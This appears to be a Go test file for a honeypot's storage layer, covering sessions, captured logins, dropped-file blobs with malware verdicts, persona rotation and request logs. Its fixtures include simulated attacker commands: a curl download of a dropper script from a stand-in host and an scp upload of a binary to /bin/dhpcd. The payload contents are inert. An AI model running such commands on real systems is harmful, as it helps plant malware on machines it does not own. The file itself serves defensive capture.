package store

import (
	"bytes"
	"path/filepath"
	"testing"
	"time"
)

func TestStoreLifecycle(t *testing.T) {
	ctx := t.Context()
	dbPath := filepath.Join(t.TempDir(), "honeypot.db")
	st, err := Open(ctx, dbPath)
	if err != nil {
		t.Fatalf("Open() error = %v", err)
	}
	defer func() {
		if err := st.Close(); err != nil {
			t.Error(err)
		}
	}()

	// Sessions & events.
	start := time.Date(2026, 12, 4, 15, 0, 0, 0, time.UTC)
	sess := &Session{
		SID:           "sess-001",
		Env:           "solaris11",
		Hostname:      "t4-gw01",
		OS:            "Solaris 11.2",
		Arch:          "sun4v",
		User:          "root",
		AuthMethod:    "password",
		Password:      "hunter2",
		ClientVersion: "SSH-2.0-OpenSSH_9.6",
		RemoteAddr:    "203.0.113.5:54321",
		RemoteIP:      "203.0.113.5",
		LocalAddr:     "10.0.0.1:2222",
		StartTime:     start,
	}
	if err := st.SaveSession(ctx, sess); err != nil {
		t.Fatalf("SaveSession() error = %v", err)
	}
	if err := st.AppendEvent(ctx, &Event{SID: "sess-001", TS: start.Add(time.Second), Kind: "cmd", Input: "uname -a", Output: "SunOS\n"}); err != nil {
		t.Fatalf("AppendEvent() error = %v", err)
	}
	if err := st.RecordAuth(ctx, &AuthAttempt{
		SID: "sess-001", RemoteIP: "203.0.113.5", User: "root", Method: "password", Secret: "hunter2", Accepted: true,
	}); err != nil {
		t.Fatalf("RecordAuth() error = %v", err)
	}

	got, err := st.GetSession(ctx, "sess-001")
	if err != nil {
		t.Fatalf("GetSession() error = %v", err)
	}
	if got.Password != "hunter2" || len(got.Events) != 1 || got.Events[0].Input != "uname -a" {
		t.Errorf("GetSession() = %+v", got)
	}
	attempts, err := st.ListAuthAttempts(ctx, "sess-001")
	if err != nil || len(attempts) != 1 || attempts[0].Secret != "hunter2" {
		t.Errorf("ListAuthAttempts() = %+v, %v", attempts, err)
	}

	// Overlay nodes, blob deduplication, verdicts, and expiration.
	payload := []byte("#!/bin/sh\necho dropped payload larger than thirty-two bytes\n")
	if err := st.SaveNode(ctx, "solaris11", "203.0.113.5", &Node{
		Path:  "/tmp/drop.sh",
		Kind:  KindFile,
		Mode:  0o755,
		MTime: start,
		Data:  payload,
	}); err != nil {
		t.Fatalf("SaveNode(file) error = %v", err)
	}
	if err := st.SaveNode(ctx, "solaris11", "203.0.113.5", &Node{
		Path: "/etc/motd",
		Kind: KindWhiteout,
	}); err != nil {
		t.Fatalf("SaveNode(whiteout) error = %v", err)
	}

	nodes, err := st.LoadNodes(ctx, "solaris11", "203.0.113.5")
	if err != nil || len(nodes) != 2 {
		t.Fatalf("LoadNodes() = %+v, %v", nodes, err)
	}
	if nodes[1].Path != "/tmp/drop.sh" || !bytes.Equal(nodes[1].Data, payload) {
		t.Errorf("loaded file node = %+v", nodes[1])
	}
	if err := st.SetBlobVerdict(ctx, nodes[1].SHA256, `{"status":"malicious"}`); err != nil {
		t.Fatalf("SetBlobVerdict() error = %v", err)
	}
	if err := st.RecordSampleRef(ctx, &SampleRef{
		SHA256:  nodes[1].SHA256,
		SID:     "sess-001",
		TS:      start,
		Op:      "write",
		Path:    "/tmp/drop.sh",
		Command: "curl -LO https://example.com/drop.sh",
	}); err != nil {
		t.Fatalf("RecordSampleRef(write) error = %v", err)
	}
	if err := st.RecordSampleRef(ctx, &SampleRef{
		SHA256:  nodes[1].SHA256,
		SID:     "sess-001",
		TS:      start.Add(time.Second),
		Op:      "read",
		Path:    "/tmp/drop.sh",
		Command: "cat /tmp/drop.sh",
	}); err != nil {
		t.Fatalf("RecordSampleRef(read) error = %v", err)
	}
	blobs, err := st.ListBlobs(ctx, 10)
	if err != nil || len(blobs) != 1 || blobs[0].Verdict != `{"status":"malicious"}` || len(blobs[0].Refs) != 2 {
		t.Errorf("ListBlobs() = %+v, %v", blobs, err)
	}
	sessRefs, err := st.ListSampleRefsBySession(ctx, "sess-001")
	if err != nil || len(sessRefs) != 2 || sessRefs[0].Op != "write" || sessRefs[1].Op != "read" {
		t.Errorf("ListSampleRefsBySession() = %+v, %v", sessRefs, err)
	}

	// ListPendingVerdictBlobs skips already-analyzed blobs and returns pending dropped blobs.
	pendingData := []byte("unverdicted dropped elf payload longer than sixteen bytes")
	pendingDigest, _, err := st.PutBlob(ctx, pendingData, start.Add(2*time.Second))
	if err != nil {
		t.Fatalf("PutBlob(pending): %v", err)
	}
	if err := st.RecordSampleRef(ctx, &SampleRef{
		SHA256: pendingDigest, SID: "sess-001", TS: start.Add(2 * time.Second),
		Op: "write", Path: "/bin/dhpcd", Command: "scp -t /bin/dhpcd",
	}); err != nil {
		t.Fatalf("RecordSampleRef(pending): %v", err)
	}
	pendingBlobs, err := st.ListPendingVerdictBlobs(ctx, 16, 10)
	if err != nil || len(pendingBlobs) != 1 || !bytes.Equal(pendingBlobs[0].SHA256, pendingDigest) || pendingBlobs[0].Path != "/bin/dhpcd" {
		t.Errorf("ListPendingVerdictBlobs() = %+v, %v", pendingBlobs, err)
	}

	// Expire overlays with a future cutoff removes nodes/overlays but retains blobs.
	expired, err := st.ExpireOverlays(ctx, time.Now().UTC().Add(time.Hour))
	if err != nil || expired != 1 {
		t.Errorf("ExpireOverlays() = %d, %v", expired, err)
	}
	nodesAfter, err := st.LoadNodes(ctx, "solaris11", "203.0.113.5")
	if err != nil || len(nodesAfter) != 0 {
		t.Errorf("LoadNodes() after expire = %d, %v", len(nodesAfter), err)
	}
	if _, err := st.GetBlob(ctx, nodes[1].SHA256); err != nil {
		t.Errorf("blob should remain after overlay expiry: %v", err)
	}

	// LLM cache.
	if err := st.PutCache(ctx, "solaris11:man ls", "LS(1)\n"); err != nil {
		t.Fatalf("PutCache() error = %v", err)
	}
	if val, ok, err := st.GetCache(ctx, "solaris11:man ls"); err != nil || !ok || val != "LS(1)\n" {
		t.Errorf("GetCache() = %q, %v, %v", val, ok, err)
	}
}

func TestOpenInMemory(t *testing.T) {
	st, err := Open(t.Context(), "")
	if err != nil {
		t.Fatalf("Open(in-memory) error = %v", err)
	}
	defer func() {
		if err := st.Close(); err != nil {
			t.Error(err)
		}
	}()
	if _, inserted, err := st.PutBlob(t.Context(), []byte("abc"), time.Now().UTC()); err != nil || !inserted {
		t.Errorf("first PutBlob() = %v, %v", inserted, err)
	}
	if _, inserted, err := st.PutBlob(t.Context(), []byte("abc"), time.Now().UTC()); err != nil || inserted {
		t.Errorf("second PutBlob() should deduplicate: %v, %v", inserted, err)
	}
	// Regression test: empty files (Data == nil, e.g. `touch test`) must satisfy blobs FK.
	if err := st.SaveNode(t.Context(), "solaris11", "192.0.2.1", &Node{
		Path: "/tmp/empty",
		Kind: KindFile,
		Mode: 0o644,
		Data: nil,
	}); err != nil {
		t.Fatalf("SaveNode(nil Data) error = %v", err)
	}
}

func TestSyncPersonaState(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("Open() error = %v", err)
	}
	defer func() {
		if err := st.Close(); err != nil {
			t.Error(err)
		}
	}()

	if changed, cleared, err := st.SyncPersonaState(ctx, "solaris11"); err != nil || changed || cleared != 0 {
		t.Fatalf("initial SyncPersonaState = (%v, %d, %v), want (false, 0, nil)", changed, cleared, err)
	}
	if err := st.SaveNode(ctx, "solaris11", "192.0.2.1", &Node{
		Path: "/tmp/bot.sh", Kind: KindFile, Mode: 0o755, Data: []byte("echo hi\n"),
	}); err != nil {
		t.Fatal(err)
	}
	oldTS := time.Now().UTC().Add(-time.Hour)
	if err := st.RecordAuth(ctx, &AuthAttempt{
		TS: oldTS, SID: "s1", RemoteIP: "192.0.2.1", User: "root", Method: "password", Secret: "pass", Accepted: true,
	}); err != nil {
		t.Fatal(err)
	}

	// Reboot with the same persona preserves overlays and auth lock.
	if changed, cleared, err := st.SyncPersonaState(ctx, "solaris11"); err != nil || changed || cleared != 0 {
		t.Fatalf("same-persona SyncPersonaState = (%v, %d, %v), want (false, 0, nil)", changed, cleared, err)
	}
	if nodes, err := st.LoadNodes(ctx, "solaris11", "192.0.2.1"); err != nil || len(nodes) != 1 {
		t.Fatalf("LoadNodes after same-persona reboot = %v, %v", nodes, err)
	}
	if cred, err := st.FirstAcceptedCred(ctx, "192.0.2.1"); err != nil || cred.User != "root" {
		t.Fatalf("FirstAcceptedCred after same-persona reboot = %+v, %v", cred, err)
	}

	// Rotating to a different persona clears overlays and resets auth locks.
	if changed, cleared, err := st.SyncPersonaState(ctx, "plan9"); err != nil || !changed || cleared != 1 {
		t.Fatalf("rotated SyncPersonaState = (%v, %d, %v), want (true, 1, nil)", changed, cleared, err)
	}
	if nodes, err := st.LoadNodes(ctx, "solaris11", "192.0.2.1"); err != nil || len(nodes) != 0 {
		t.Fatalf("LoadNodes after rotation = %v, %v, want empty", nodes, err)
	}
	if cred, err := st.FirstAcceptedCred(ctx, "192.0.2.1"); err != nil || cred.User != "" {
		t.Fatalf("FirstAcceptedCred after rotation = %+v, %v, want empty", cred, err)
	}
	// Historical audit records remain intact.
	if attempts, err := st.ListAuthAttempts(ctx, "s1"); err != nil || len(attempts) != 1 {
		t.Fatalf("ListAuthAttempts after rotation = %v, %v, want 1", attempts, err)
	}
}

func TestAppendRequestRecordNilBody(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("Open() error = %v", err)
	}
	defer func() {
		if err := st.Close(); err != nil {
			t.Error(err)
		}
	}()

	now := time.Now().UTC().Truncate(time.Second)
	for _, tc := range []struct {
		proto, method, target string
		port                  int
	}{
		{"http", "GET", "/geoserver/wfs?service=WFS&request=GetCapabilities", 8080},
		{"docker", "GET", "/version", 2375},
	} {
		rec := &RequestRecord{
			TS:           now,
			Protocol:     tc.proto,
			Env:          "ubuntu-amd64",
			Hostname:     "ml-node-01",
			RemoteAddr:   "198.51.100.30:40000",
			Port:         tc.port,
			Method:       tc.method,
			Target:       tc.target,
			Body:         nil,
			BodyComplete: true,
			Status:       200,
			Disposition:  "responded",
		}
		if err := st.AppendRequestRecord(ctx, rec); err != nil {
			t.Fatalf("AppendRequestRecord(%s %s): %v", tc.proto, tc.target, err)
		}
		if rec.ID <= 0 {
			t.Errorf("expected positive ID for %s %s, got %d", tc.proto, tc.target, rec.ID)
		}
	}

	got, err := st.ListUnsyncedRequestRecords(ctx, 10)
	if err != nil {
		t.Fatalf("ListUnsyncedRequestRecords: %v", err)
	}
	if len(got) != 2 {
		t.Fatalf("got %d unsynced request records, want 2", len(got))
	}
	if got[0].Protocol != "http" || got[1].Protocol != "docker" {
		t.Errorf("unexpected protocols: %q, %q", got[0].Protocol, got[1].Protocol)
	}
}

func TestEndOpenSessions(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, filepath.Join(t.TempDir(), "honeypot.db"))
	if err != nil {
		t.Fatalf("Open() error = %v", err)
	}
	defer func() {
		if err := st.Close(); err != nil {
			t.Error(err)
		}
	}()

	start := time.Date(2026, 12, 11, 9, 0, 0, 0, time.UTC)
	for _, s := range []*Session{
		{SID: "killed", StartTime: start},
		{SID: "silent", StartTime: start},
		{SID: "closed", StartTime: start, EndTime: start.Add(time.Minute)},
	} {
		if err := st.SaveSession(ctx, s); err != nil {
			t.Fatalf("SaveSession(%s) error = %v", s.SID, err)
		}
	}
	for _, d := range []time.Duration{5 * time.Second, 40 * time.Second} {
		if err := st.AppendEvent(ctx, &Event{SID: "killed", TS: start.Add(d), Kind: "cmd", Input: "uname -a"}); err != nil {
			t.Fatalf("AppendEvent() error = %v", err)
		}
	}
	if unsynced, err := st.ListUnsyncedSessions(ctx, 10); err != nil || len(unsynced) != 1 {
		t.Fatalf("ListUnsyncedSessions() before = %v, %v; want only the closed session", unsynced, err)
	}

	n, err := st.EndOpenSessions(ctx)
	if err != nil || n != 2 {
		t.Fatalf("EndOpenSessions() = %d, %v; want 2, nil", n, err)
	}
	for sid, want := range map[string]time.Time{
		"killed": start.Add(40 * time.Second), // its last command
		"silent": start,                       // no events: its start
		"closed": start.Add(time.Minute),      // untouched
	} {
		got, err := st.GetSession(ctx, sid)
		if err != nil {
			t.Fatalf("GetSession(%s) error = %v", sid, err)
		}
		if !got.EndTime.Equal(want) {
			t.Errorf("%s end time = %v, want %v", sid, got.EndTime, want)
		}
	}
	if unsynced, err := st.ListUnsyncedSessions(ctx, 10); err != nil || len(unsynced) != 3 {
		t.Errorf("ListUnsyncedSessions() after = %v, %v; want all 3", unsynced, err)
	}
	if n, err := st.EndOpenSessions(ctx); err != nil || n != 0 {
		t.Errorf("second EndOpenSessions() = %d, %v; want 0, nil", n, err)
	}
}

// TestLoadNodesSharesContent checks that copies of one file, such as a
// payload dropped under a new name on every visit, load as one buffer.
func TestLoadNodesSharesContent(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close() //nolint:errcheck // in-memory store
	payload := []byte("the same payload")
	for _, p := range []string{"/tmp/a", "/tmp/b"} {
		if err := st.SaveNode(ctx, "solaris11", "203.0.113.6", &Node{Path: p, Kind: KindFile, Data: payload}); err != nil {
			t.Fatal(err)
		}
	}
	nodes, err := st.LoadNodes(ctx, "solaris11", "203.0.113.6")
	if err != nil || len(nodes) != 2 {
		t.Fatalf("LoadNodes() = %+v, %v", nodes, err)
	}
	if !bytes.Equal(nodes[1].Data, payload) || &nodes[0].Data[0] != &nodes[1].Data[0] {
		t.Errorf("LoadNodes() = %+v, want shared content", nodes)
	}
}
